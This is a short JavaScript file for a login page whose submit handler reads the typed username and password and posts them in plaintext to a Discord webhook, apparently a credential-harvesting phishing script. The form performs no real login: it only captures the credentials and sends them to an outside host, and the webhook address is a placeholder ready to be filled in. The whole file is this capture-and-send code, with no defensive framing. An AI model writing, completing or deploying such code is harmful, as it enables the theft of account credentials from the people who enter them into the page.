
// scripts.js
document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;

    // Send account information to Discord webhook
    fetch('https://discord.com/api/webhooks/YOUR_WEBHOOK_URL', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            content: `New login detected!\nUsername: ${username}\nPassword: ${password}`
        })
    })
    .then(response => response.json())
    .then(data => {
        console.log('Success:', data);
        alert('Data sent to webhook successfully!');
    })
    .catch(error => console.error('Error:', error));
});
